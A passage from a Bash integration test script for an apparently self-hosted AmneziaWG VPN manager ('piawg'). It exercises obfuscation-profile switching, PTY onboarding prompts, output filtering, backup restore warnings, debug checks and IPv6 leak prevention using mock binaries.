[[ -f "$P2_PTY31_DIR/.obfs_initialized" ]] || fail "PTY piawg -a choosing 3.1 did not write .obfs_initialized"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY31_DIR/configs/pty31.conf" || fail "PTY piawg -a client did not get 3.1 HeaderProtectionKey"

# 22c. Real-TTY piawg -a first-time onboarding: press Enter -> keeps 2.0 WITHOUT rebuilding interface
P2_PTY20_DIR="$TMP_ROOT/p2_pty20"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$P2_PTY20_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

pty20_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$P2_PTY20_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  run_pty 10 "|n" "$PIAWG_BIN" -a pty20
)
echo "$pty20_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a (Enter) did not show first-time setup menu"
[[ ! -f "$OBFS_LOCK_SEEN" ]] || fail "PTY piawg -a (Enter keeping 2.0) unexpectedly rebuilt interface"
[[ -f "$P2_PTY20_DIR/.obfs_initialized" ]] || fail "PTY piawg -a (Enter) did not write .obfs_initialized"
[[ "$(grep -cE '^H[1-4] = [0-9]+-[0-9]+$' "$P2_PTY20_DIR/configs/pty20.conf")" == "4" ]] || fail "PTY piawg -a (Enter) did not keep 2.0 profile"

# Delete all clients -> re-running piawg -a in real PTY must NOT ask protocol again
PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r pty20 -y >/dev/null
pty_repeat_out=$(
  PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "n" "$PIAWG_BIN" -a pty_second
)
! echo "$pty_repeat_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a re-prompted after deleting all clients despite .obfs_initialized"
[[ -f "$P2_PTY20_DIR/configs/pty_second.conf" ]] || fail "PTY second client not created"

# 22d. Real-TTY piawg -a after piawg -obfs 3.1 -y does NOT prompt again and inherits 3.1
P2_AFTER_OBFS_DIR="$TMP_ROOT/p2_after_obfs"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
pty_after_out=$(
  PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "n" "$PIAWG_BIN" -a after31
)
! echo "$pty_after_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a prompted after piawg -obfs 3.1 -y"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_AFTER_OBFS_DIR/configs/after31.conf" || fail "PTY piawg -a after -obfs 3.1 did not inherit 3.1"

# 22e. Real-TTY interactive piawg -obfs menu hides utr & 1.5, notes UTR 6.6.123+ on 2.0, warns on existing clients, and switches cleanly
obfs_cancel_out=$(
  PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "q" "$PIAWG_BIN" -obfs
)
echo "$obfs_cancel_out" | grep -q "1) 2.0" && echo "$obfs_cancel_out" | grep -q "2) 3.1" && echo "$obfs_cancel_out" | grep -q "3) rotate" || fail "interactive piawg -obfs menu missing expected 3 options"
echo "$obfs_cancel_out" | grep -q "6.6.123+" || fail "interactive piawg -obfs menu missing 6.6.123+ UTR note"
! echo "$obfs_cancel_out" | grep -qE "3\) utr|1\.5" || fail "interactive piawg -obfs menu leaked hidden utr or 1.5 option"

obfs_31_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "2|y" "$PIAWG_BIN" -obfs
)
echo "$obfs_31_out" | grep -q "IMMEDIATELY disconnect" || fail "interactive piawg -obfs did not show disconnect warning when clients exist"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY20_DIR/awg0.conf" || fail "interactive piawg -obfs option 2 did not switch to 3.1"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY20_DIR/configs/pty_second.conf" || fail "interactive piawg -obfs option 2 did not sync 3.1 to client"
grep -q "^ContentPaddingAddition = 10-100$" "$P2_PTY20_DIR/awg0.conf" || fail "interactive piawg -obfs 3.1 did not preserve ContentPaddingAddition = 10-100"

# CLI-only utr switching still works cleanly when invoked explicitly
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -obfs utr -y >/dev/null
[[ "$(grep -cE '^H[1-4] = [0-9]+$' "$P2_PTY20_DIR/awg0.conf")" == "4" ]] || fail "CLI piawg -obfs utr did not switch server to utr"
[[ "$(grep -cE '^H[1-4] = [0-9]+$' "$P2_PTY20_DIR/configs/pty_second.conf")" == "4" ]] || fail "CLI piawg -obfs utr did not sync utr to client"

pass "piawg Phase 2 (PTY first-time onboarding, interactive -obfs menu hiding utr & 1.5, CLI-only utr, non-TTY fallback & .obfs_initialized persistence)"

# 23. rebuild_awg_iface awg-quick output filter: hides userspace-fallback boilerplate while preserving real errors & exit codes
FILTER_OBFS_QUICK="$TMP_ROOT/mock_obfs_quick_filter"
cat << 'EOF' > "$FILTER_OBFS_QUICK"
#!/bin/bash
action="${1:-}"
target="${2:-}"
if [[ -f "$OBFS_RELOAD_LOCK" ]]; then
  echo "$action" >> "$OBFS_LOCK_SEEN"
fi
cat << 'OUT' >&2
[#] ip link add awg0 type amneziawg
Error: Unknown device type.
[!] Missing WireGuard (Amnezia VPN) kernel module. Falling back to slow userspace implementation.
[#] amneziawg-go awg0
┌──────────────────────────────────────────────────────────────┐
│       Running amneziawg-go is not required because this      │
└──────────────────────────────────────────────────────────────┘
[#] awg setconf awg0 /dev/fd/63
[#] ip link set mtu 1280 up dev awg0
OUT
case "$action" in
  down)
    rm -f "$OBFS_LIVE_CONF"
    exit 0
    ;;
  up)
    if [[ "${MOCK_QUICK_FAIL:-0}" == "1" ]]; then
      echo "REAL_ERROR: invalid PostUp rule on obfs rebuild" >&2
      exit 2
    fi
    cp "$target" "$OBFS_LIVE_CONF"
    if [[ -n "${MOCK_BG_PIDFILE:-}" ]]; then
      # Simulate amneziawg-go background daemon and verify stdin is detached from PTY
      [[ ! -t 0 ]] && echo "stdin_not_tty" > "${MOCK_BG_PIDFILE}.tty"
      (sleep 30) </dev/null >/dev/null 2>&1 &
      echo "$!" > "$MOCK_BG_PIDFILE"
    fi
    exit 0
    ;;
  *)
    exit 1
    ;;
esac
EOF
chmod +x "$FILTER_OBFS_QUICK"

FLT_DIR="$TMP_ROOT/obfs_filter_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$FLT_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$FLT_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

flt_ok_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  "$PIAWG_BIN" -obfs 3.1 -y 2>&1
)
! echo "$flt_ok_out" | grep -q "Unknown device type" || fail "rebuild_awg_iface filter leaked 'Unknown device type'"
! echo "$flt_ok_out" | grep -q "Missing WireGuard" || fail "rebuild_awg_iface filter leaked kmod warning"
! echo "$flt_ok_out" | grep -q "Running amneziawg-go is not required" || fail "rebuild_awg_iface filter leaked amneziawg-go box"
echo "$flt_ok_out" | grep -q "\[#\] amneziawg-go awg0" || fail "rebuild_awg_iface filter stripped legitimate amneziawg-go line"
echo "$flt_ok_out" | grep -q "ip link set mtu 1280 up dev awg0" || fail "rebuild_awg_iface filter stripped legitimate ip link line"

flt_fail_rc=0
flt_fail_out=$(
  MOCK_QUICK_FAIL=1 PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  "$PIAWG_BIN" -obfs 2.0 -y 2>&1
) || flt_fail_rc=$?
(( flt_fail_rc != 0 )) || fail "rebuild_awg_iface did not propagate awg-quick up failure"
echo "$flt_fail_out" | grep -q "REAL_ERROR: invalid PostUp rule on obfs rebuild" || fail "rebuild_awg_iface hid real awg-quick error"
echo "$flt_fail_out" | grep -q "piawg -rs" || fail "rebuild_awg_iface failure missing piawg -rs restore hint"
[[ ! -f "$OBFS_RELOAD_LOCK" ]] || fail "rebuild_awg_iface failure left reload lock behind"

# Verify background daemon spawned by awg-quick up inside a real PTY survives PTY close (setsid + SIGHUP immunity)
BG_PIDFILE="$TMP_ROOT/mock_awg_bg.pid"
rm -f "$BG_PIDFILE" "${BG_PIDFILE}.tty"
PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  MOCK_BG_PIDFILE="$BG_PIDFILE" \
  run_pty 10 "__NONE__" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
[[ -f "${BG_PIDFILE}.tty" ]] || fail "awg-quick up inherited PTY stdin"
bg_pid=$(cat "$BG_PIDFILE" 2>/dev/null || true)
[[ -n "$bg_pid" ]] || fail "mock background daemon pid missing"
sleep 0.3
if ! kill -0 "$bg_pid" 2>/dev/null; then
  fail "background daemon spawned by awg-quick up died after PTY closed (SIGHUP/setsid failure)"
fi
kill "$bg_pid" 2>/dev/null || true
pass "rebuild_awg_iface isolates PTY/SIGHUP (setsid), filters userspace boilerplate & preserves real errors"

# 25. Jmin/Jmax bounds verification across repeated runs (50 iterations) for all profiles + entrypoint.sh
python3 - "$PIAWG_BIN" "$ENTRYPOINT_BIN" "$OBFS_BIN/awg" << 'PY'
import re, subprocess, sys

piawg_bin, entrypoint_bin, mock_awg = sys.argv[1], sys.argv[2], sys.argv[3]

def extract_func(path, name):
    with open(path, "r", encoding="utf-8") as f:
        lines = f.readlines()
    out, capturing = [], False
    for line in lines:
        if re.match(rf"^{re.escape(name)}\(\)\s*\{{", line):
            capturing = True
        if capturing:
            out.append(line)
            if line.strip() == "}":
                break
    assert out, f"Function {name} not found in {path}"
    return "".join(out)

piawg_fn = extract_func(piawg_bin, "generate_profile_obfs_params")
entry_fn = extract_func(entrypoint_bin, "generate_obfs_params")

def check_j_bounds(output, label):
    vals = {}
    for line in output.splitlines():
        m = re.match(r"^(Jmin|Jmax)\s*=\s*(\d+)\s*$", line.strip())
        if m:
            vals[m.group(1)] = int(m.group(2))
    assert "Jmin" in vals and "Jmax" in vals, f"{label}: missing Jmin/Jmax in output"
    jmin, jmax = vals["Jmin"], vals["Jmax"]
    assert 10 <= jmin <= 50, f"{label}: Jmin={jmin} out of 10..50"
    assert jmin + 10 <= jmax <= 120, f"{label}: Jmax={jmax} out of ({jmin}+10)..120"
    assert jmin < jmax, f"{label}: Jmin={jmin} not strictly < Jmax={jmax}"

# 50 iterations per profile in bin/piawg
for prof in ("2.0", "3.1", "utr", "1.5"):
    script = f'REAL_AWG="{mock_awg}"\nerr() {{ echo "$*" >&2; }}\n{piawg_fn}\nfor _i in $(seq 1 50); do generate_profile_obfs_params "{prof}"; echo "---"; done\n'
    res = subprocess.run(["bash", "-c", script], capture_output=True, text=True, check=True)
    blocks = [b for b in res.stdout.split("---\n") if b.strip()]
    assert len(blocks) == 50, f"piawg {prof}: expected 50 blocks, got {len(blocks)}"
    for idx, blk in enumerate(blocks):
        check_j_bounds(blk, f"piawg/{prof}#{idx+1}")

# 50 iterations in docker/entrypoint.sh
entry_script = f'{entry_fn}\nfor _i in $(seq 1 50); do generate_obfs_params; echo "---"; done\n'
res = subprocess.run(["bash", "-c", entry_script], capture_output=True, text=True, check=True)
blocks = [b for b in res.stdout.split("---\n") if b.strip()]
assert len(blocks) == 50, f"entrypoint: expected 50 blocks, got {len(blocks)}"
for idx, blk in enumerate(blocks):
    check_j_bounds(blk, f"entrypoint#{idx+1}")
PY
pass "Jmin/Jmax bounds verified across 50 iterations for all profiles (2.0, 3.1, utr, 1.5) and entrypoint.sh"

# 26. cmd_restore cross-profile warning & need_restart=1 preservation (no rebuild_awg_iface)
RS_PROF_DIR="$TMP_ROOT/restore_prof_warn"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$RS_PROF_DIR/awg0.conf" "$OBFS_LIVE_CONF"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -bk >/dev/null
bk_20_file=$(find "$RS_PROF_DIR/backups" -maxdepth 1 -type f -name 'piawg-backup-*.tgz' | head -n 1)
[[ -n "$bk_20_file" ]] || fail "failed to create initial 2.0 backup for cross-profile restore test"
bk_20_name=$(basename "$bk_20_file")

# Switch live config from 2.0 -> 3.1
PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  "$PIAWG_BIN" -obfs 3.1 -y >/dev/null

# Sentinel awg-quick to prove cmd_restore does NOT invoke rebuild_awg_iface
NO_REBUILD_QUICK="$TMP_ROOT/no_rebuild_awg_quick"
cat > "$NO_REBUILD_QUICK" << 'EOF'
#!/usr/bin/env bash
echo "UNEXPECTED_AWG_QUICK_CALL" >&2
exit 99
EOF
chmod +x "$NO_REBUILD_QUICK"

rs_cross_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 \
  REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$NO_REBUILD_QUICK" \
  "$PIAWG_BIN" -rs "$bk_20_name" -y 2>&1
)
echo "$rs_cross_out" | grep -q "WARNING: Obfuscation profile will change: 3.1 -> 2.0" || fail "cmd_restore missing cross-profile warning (got: $rs_cross_out)"
echo "$rs_cross_out" | grep -q "container/service restart required to apply all changes" || fail "cmd_restore did not preserve need_restart=1 warning (got: $rs_cross_out)"
echo "$rs_cross_out" | grep -q "piawg -obfs" || fail "cmd_restore missing post-restore piawg -obfs reminder (got: $rs_cross_out)"
! echo "$rs_cross_out" | grep -q "UNEXPECTED_AWG_QUICK_CALL" || fail "cmd_restore unexpectedly called awg-quick/rebuild_awg_iface"

# Same-profile restore (2.0 -> 2.0) must NOT print cross-profile warning
rs_same_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 \
  REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$NO_REBUILD_QUICK" \
  "$PIAWG_BIN" -rs "$bk_20_name" -y 2>&1
)
! echo "$rs_same_out" | grep -q "Obfuscation profile will change" || fail "cmd_restore printed spurious cross-profile warning on same-profile restore"
pass "cmd_restore prints cross-profile warning (3.1 -> 2.0), piawg -obfs note & preserves need_restart=1 flow"

# 27. cmd_debug in Docker mode (PIAWG_TEST_DOCKER=1) requires amneziawg-go and rejects host kernel module fallback
DBG_KMOD_BIN="$TMP_ROOT/dbg_kmod_bin"
mkdir -p "$DBG_KMOD_BIN"
cp "$OBFS_BIN/awg" "$OBFS_BIN/ip" "$OBFS_BIN/iptables" "$OBFS_BIN/ss" "$OBFS_BIN/sysctl" "$OBFS_BIN/systemctl" "$DBG_KMOD_BIN/"
cat > "$DBG_KMOD_BIN/pgrep" << 'EOF'
#!/bin/bash
exit 1
EOF
cat > "$DBG_KMOD_BIN/lsmod" << 'EOF'
#!/bin/bash
echo "Module                  Size  Used by"
echo "amneziawg             123456  0"
EOF
chmod +x "$DBG_KMOD_BIN/pgrep" "$DBG_KMOD_BIN/lsmod"
cp "$RS_PROF_DIR/awg0.conf" "$OBFS_LIVE_CONF"

dbg_docker_rc=0
dbg_docker_out=$(
  PATH="$DBG_KMOD_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_TEST_DOCKER=1 \
  PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$DBG_KMOD_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || dbg_docker_rc=$?
(( dbg_docker_rc != 0 )) || fail "cmd_debug in Docker mode passed without amneziawg-go process (got: $dbg_docker_out)"
echo "$dbg_docker_out" | grep -q "amneziawg-go (awg0) userspace process is not running" || fail "cmd_debug in Docker mode missing amneziawg-go FAIL line (got: $dbg_docker_out)"
! echo "$dbg_docker_out" | grep -q "amneziawg kernel module is loaded" || fail "cmd_debug in Docker mode accepted host kernel module fallback"

dbg_host_out=$(
  PATH="$DBG_KMOD_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$DBG_KMOD_BIN/awg" "$PIAWG_BIN" -d 2>&1
)
echo "$dbg_host_out" | grep -q "amneziawg kernel module is loaded" || fail "cmd_debug on native host did not accept amneziawg kernel module (got: $dbg_host_out)"
echo "$dbg_host_out" | grep -q "All core checks passed!" || fail "cmd_debug on native host failed with kernel module loaded (got: $dbg_host_out)"
pass "cmd_debug requires amneziawg-go in Docker mode (no host kmod fallback) and accepts kmod on native host"

# 28. IPv6 leak prevention (ULA + ip6tables FORWARD REJECT, auto-probe, -ipv4 only, unified dual-stack across profiles, backup/restore & graceful fallback)
V6_DIR="$TMP_ROOT/ipv6_block_test"
V6_PROC="$TMP_ROOT/mock_proc_v6"
V6_BIN="$TMP_ROOT/mock_v6_bin"
mkdir -p "$V6_PROC" "$V6_BIN"
echo "0" > "$V6_PROC/disable_ipv6"
echo "1" > "$V6_PROC/forwarding"
cat > "$V6_BIN/ip6tables" << 'EOF'
#!/bin/bash
if [[ "${MOCK_V6_NO_REJECT:-0}" == "1" && "$*" == *"REJECT"* ]]; then
  exit 2
fi
if [[ "${MOCK_V6_FAIL:-0}" == "1" ]]; then
  exit 1
fi
exit 0
EOF
chmod +x "$V6_BIN/ip6tables"

v6_init_out=$(
  PATH="$V6_BIN:$PATH" \
  PIAWG_PROC_IPV6_DIR="$V6_PROC" \
  PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V6_DIR" \
  PIAWG_HOST="vpn.example.com" \
  PIAWG_SUBNET="10.8.1" \
  PIAWG_MTU="1280" \
  PIAWG_IPV6_BLOCK="1" \
  REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$v6_init_out" | grep -q "IPv6 leak prevention active (ULA: fd00:10:8:1::/64" || fail "entrypoint did not activate IPv6 leak prevention (got: $v6_init_out)"
grep -q "^Address = 10.8.1.1/24, fd00:10:8:1::1/64$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing server ULA address"
grep -q "^PostUp = ip6tables -I FORWARD 1 -i %i -j REJECT --reject-with icmp6-adm-prohibited$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing ip6tables FORWARD REJECT PostUp"
grep -q "^PostDown = ip6tables -D FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null || true$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing ip6tables FORWARD REJECT PostDown"
grep -q '^PIAWG_IPV6_BLOCK="1"$' "$V6_DIR/setupVars.conf" || fail "setupVars.conf missing PIAWG_IPV6_BLOCK=1"

# Default peer gets ULA /128 + ::/0
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v6peer -y >/dev/null
grep -q "^Address = 10.8.1.2/32, fd00:10:8:1::2/128$" "$V6_DIR/configs/v6peer.conf" || fail "v6peer.conf missing client ULA /128"
grep -q "^AllowedIPs = 0.0.0.0/0, ::/0$" "$V6_DIR/configs/v6peer.conf" || fail "v6peer.conf missing ::/0 in AllowedIPs"
grep -q "^AllowedIPs = 10.8.1.2/32, fd00:10:8:1::2/128$" "$V6_DIR/awg0.conf" || fail "server awg0.conf missing v6peer ULA /128"

# -ipv4 peer coexists without IPv6, and --ipv4 is rejected & not advertised in help
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v4peer -ipv4 -y >/dev/null
grep -q "^Address = 10.8.1.3/32$" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) should be IPv4-only Address"
grep -q "^AllowedIPs = 0.0.0.0/0$" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) should be IPv4-only AllowedIPs"
! grep -q "fd00:" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) leaked ULA"
grep -q "^AllowedIPs = 10.8.1.3/32$" "$V6_DIR/awg0.conf" || fail "server awg0.conf v4peer should be IPv4-only"

if PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v4reject --ipv4 -y &>/dev/null; then
  fail "piawg -a should reject deprecated --ipv4 flag"
fi
if PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a -h | grep -q -- "--ipv4"; then
  fail "piawg -a -h should not advertise --ipv4"
fi

# Backup & restore validates ip6tables PostDown (2>/dev/null || true) cleanly
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -bk >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -rs 1 -y >/dev/null

# All profiles (including utr) default to dual-stack unless -ipv4 is explicitly passed
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -obfs utr -y >/dev/null
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a utrdual -y >/dev/null
grep -q "^Address = 10.8.1.4/32, fd00:10:8:1::4/128$" "$V6_DIR/configs/utrdual.conf" || fail "utrdual.conf should default to dual-stack Address"
grep -q "^AllowedIPs = 0.0.0.0/0, ::/0$" "$V6_DIR/configs/utrdual.conf" || fail "utrdual.conf should default to dual-stack AllowedIPs"
grep -q "^AllowedIPs = 10.8.1.4/32, fd00:10:8:1::4/128$" "$V6_DIR/awg0.conf" || fail "server awg0.conf utrdual should include ULA /128"

# Graceful fallback checks: MTU < 1280, forwarding=0, disable_ipv6=1, REJECT unsupported, PIAWG_IPV6_BLOCK=0
fb_mtu_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V6_DIR" PIAWG_MTU="1200" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_mtu_out" | grep -q "WARNING: IPv6 leak protection is off — clients with IPv6 may leak their real IP (PIAWG_MTU=1200 < 1280)." || fail "MTU=1200 did not emit expected warning (got: $fb_mtu_out)"
grep -q "^Address = 10.8.1.1/24$" "$V6_DIR/awg0.conf" || fail "fallback did not strip ULA from awg0.conf Address"
! grep -q "icmp6-adm-prohibited" "$V6_DIR/awg0.conf" || fail "fallback did not remove ip6tables PostUp/PostDown"

echo "0" > "$V6_PROC/forwarding"
fb_fwd_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_fwd" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_fwd_out" | grep -q "WARNING: IPv6 leak protection is off — clients with IPv6 may leak their real IP\." || fail "forwarding=0 warning mismatch (got: $fb_fwd_out)"
echo "$fb_fwd_out" | grep -q "HINT: Add '--sysctl net.ipv6.conf.all.forwarding=1' to fix this." || fail "forwarding=0 hint mismatch (got: $fb_fwd_out)"
echo "1" > "$V6_PROC/forwarding"

echo "1" > "$V6_PROC/disable_ipv6"
fb_dis_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_dis" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_dis_out" | grep -q "IPv6 disabled" || fail "disable_ipv6=1 probe failure not reported (got: $fb_dis_out)"
echo "0" > "$V6_PROC/disable_ipv6"

fb_rej_out=$(
  MOCK_V6_NO_REJECT=1 PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_rej" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_rej_out" | grep -q "ip6tables REJECT unsupported" || fail "REJECT unsupported probe failure not reported (got: $fb_rej_out)"

fb_off_out=$(
  PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$TMP_ROOT/v6_fb_off" PIAWG_HOST="vpn.example.com" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$fb_off_out" | grep -q "PIAWG_IPV6_BLOCK=0" || fail "PIAWG_IPV6_BLOCK=0 did not log disabled"
grep -q "^Address = 10.8.1.1/24$" "$TMP_ROOT/v6_fb_off/awg0.conf" || fail "PIAWG_IPV6_BLOCK=0 added ULA"
pass "IPv6 leak prevention (auto-probe, ULA + ip6tables REJECT, -ipv4 only, unified dual-stack, backup/restore & graceful fallbacks)"

# 29. 'IPv4 only' label across client commands (-a, -l, -c, -s, -qr & disabled list)
V4TAG_DIR="$TMP_ROOT/v4_label_test"
V4TAG_PROC="$TMP_ROOT/v4_label_proc"
V4TAG_BIN="$TMP_ROOT/v4_label_bin"
mkdir -p "$V4TAG_PROC" "$V4TAG_BIN"
echo "0" > "$V4TAG_PROC/disable_ipv6"
echo "1" > "$V4TAG_PROC/forwarding"
printf '#!/bin/bash\nexit 0\n' > "$V4TAG_BIN/ip6tables"
printf '#!/bin/bash\necho "MOCK_QR_OUTPUT"\n' > "$V4TAG_BIN/qrencode"
chmod +x "$V4TAG_BIN/ip6tables" "$V4TAG_BIN/qrencode"

PATH="$V4TAG_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V4TAG_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V4TAG_DIR" PIAWG_HOST="vpn.example.com" PIAWG_SUBNET="10.8.1" PIAWG_MTU="1280" PIAWG_IPV6_BLOCK="1" \
